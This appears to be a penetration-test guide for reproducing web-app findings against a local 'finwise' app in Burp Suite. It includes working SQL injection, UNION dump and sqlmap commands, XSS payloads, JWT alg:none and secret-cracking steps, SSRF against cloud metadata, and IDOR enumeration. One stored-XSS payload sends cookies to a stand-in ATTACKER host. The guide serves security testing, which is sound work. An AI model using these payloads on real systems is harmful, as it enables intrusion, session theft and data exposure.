# Reproducing the findings in Burp Suite

The raw HTTP request/response captures in `http-pairs/` are the portable evidence for
this engagement — they can be replayed with `curl`, imported into Burp, or read
directly. This guide shows how to recreate each finding interactively in **Burp Suite
Community or Pro**, and how to save a Burp project file (`finwise.burp`) as your own
evidence.

## 1. Set up the proxy

1. Start the app: `python3 app.py` (listens on `http://127.0.0.1:5000`).
2. In Burp: **Proxy → Options**, confirm the listener on `127.0.0.1:8080`.
3. Point your browser at the Burp proxy (or use Burp's built-in browser) and browse to
   `http://127.0.0.1:5000`. Traffic now appears in **Proxy → HTTP history**.
4. **Project → Save copy** periodically to build `finwise.burp`.

## 2. Finding-by-finding

### FW-01 — SQLi login bypass (Repeater)
- Submit the login form, then **send the `POST /login` request to Repeater**.
- Set the body to `username=admin'--&password=x`.
- Send. The response is a `302` to `/dashboard` with a `Set-Cookie: session_token=…`
  whose payload decodes to `"role":"admin"`. Decode it with **Inspector → JSON Web
  Tokens** or [jwt.io].
- Reference capture: `http-pairs/pair-01_sqli_login_bypass.txt`.

### FW-11 — UNION SQLi data dump (Repeater / Intruder)
- Send `GET /search?q=` to Repeater. Set `q` to:
  `x%' UNION SELECT username, id, password FROM users-- -` (URL-encode in Burp with
  Ctrl-U).
- The response table now lists every username and MD5 hash.
- Reference: `http-pairs/pair-04_union_sqli_dump_hashes.txt`. You can also point
  **sqlmap** at this parameter: `sqlmap -u "http://127.0.0.1:5000/search?q=1" --cookie="session_token=…" --dump -T users`.

### FW-12 — Reflected XSS
- Send `GET /search?q=<script>alert(document.domain)</script>` (URL-encoded).
- Confirm the payload is reflected unescaped in the response body.
- Reference: `http-pairs/pair-06_reflected_xss_search.txt`.

### FW-06 — Stored XSS → admin (two sessions)
- As a normal user, `POST /support` with body
  `<img src=x onerror="fetch('http://ATTACKER/c?'+document.cookie)">`.
- In a second browser profile, log in as `admin` and open `/admin/support`. In Burp's
  HTTP history you'll see the outbound `fetch` to `ATTACKER` carrying the admin cookie.

### FW-02 / FW-04 — JWT forgery (Inspector / jwt_tool)
- Grab any `session_token` from HTTP history.
- **alg:none:** in Repeater, replace the cookie with a token whose header is
  `{"alg":"none","typ":"JWT"}`, payload `{"uid":99,"username":"x","role":"admin"}`, and
  an empty signature (trailing dot). Request `/admin` → `200`.
- **Weak secret:** `jwt_tool <token> -C -d rockyou.txt` recovers `s3cr3t`, then
  `jwt_tool <token> -S hs256 -p 's3cr3t' -T` to tamper and re-sign with `role:admin`.
- Reference: `http-pairs/pair-03_jwt_algnone_admin_panel.txt`.

### FW-05 — SSRF (Repeater)
- Send `POST /profile/avatar` with body
  `url=http://127.0.0.1:5000/internal/secret`.
- Follow the redirect to `/profile`; the internal secret is echoed back.
- Try `url=http://169.254.169.254/latest/meta-data/` against a cloud host.
- Reference: `http-pairs/pair-05_ssrf_internal_secret.txt`.

### FW-09 / FW-10 — IDOR (Intruder)
- Send `GET /api/account/1` to **Intruder**; mark the `1` as the payload position.
- Payload type **Numbers**, 1–20. Start attack → each response leaks another
  customer's SSN/balance. Same for `/api/user/<id>`.
- Reference: `http-pairs/pair-02_idor_account_api.txt`.

### FW-07 — Verbose errors / debug
- Send `POST /login` with `username=admin'&password=x` (unbalanced quote) → verbose SQL
  error discloses the query and schema. Reference:
  `http-pairs/pair-07_verbose_sql_error.txt`.

### FW-15 — Missing security headers
- In **Proxy → HTTP history**, inspect any response: no `Content-Security-Policy`,
  `X-Frame-Options`, `X-Content-Type-Options` or `Strict-Transport-Security`.

## 3. Saving evidence
- **Project → Save copy as** `finwise.burp` for the full session.
- Right-click any item → **Save item** to export individual request/response pairs,
  matching the `.txt` captures in `http-pairs/`.
